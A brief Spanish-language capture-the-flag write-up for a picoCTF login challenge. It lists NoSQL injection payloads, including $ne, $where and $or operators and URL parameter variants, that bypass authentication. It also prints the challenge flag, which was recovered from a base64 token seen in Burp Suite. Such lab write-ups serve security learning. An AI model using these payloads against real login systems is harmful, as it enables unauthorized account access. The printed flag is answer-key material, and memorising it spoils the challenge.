Bueno nos presentan un login y nos aclaran que usan nosql

Probamos payloads tipicos de no sql i
(aca aclaro que use los de PayloadAllTheThings pero no me funcionaron, luego encontre estos googleando)
```
{"$ne": -1}
{"$in": []}
{"$and": [ {"id": 5}, {"id": 6} ]}
{"$where":  "return true"}
{"$or": [{},{"foo":"1"}]}
site.com/page?query=term || '1'=='1
site.com/page?user[$ne]=nobody
site.com/page?user=;return true
```

Probé el primero en ambos campos (email  y password) y logre entrar

Al principio no vi nada raro, pero si nos logueamos de esta forma traves de burpsuite en la respuesta veremos un token en base 64 que desencodeado nos da la flag

```
picoCTF{jBhD2y7XoNzPv_1YxS9Ew5qL0uI6pasql_injection_25ba4de1}
```

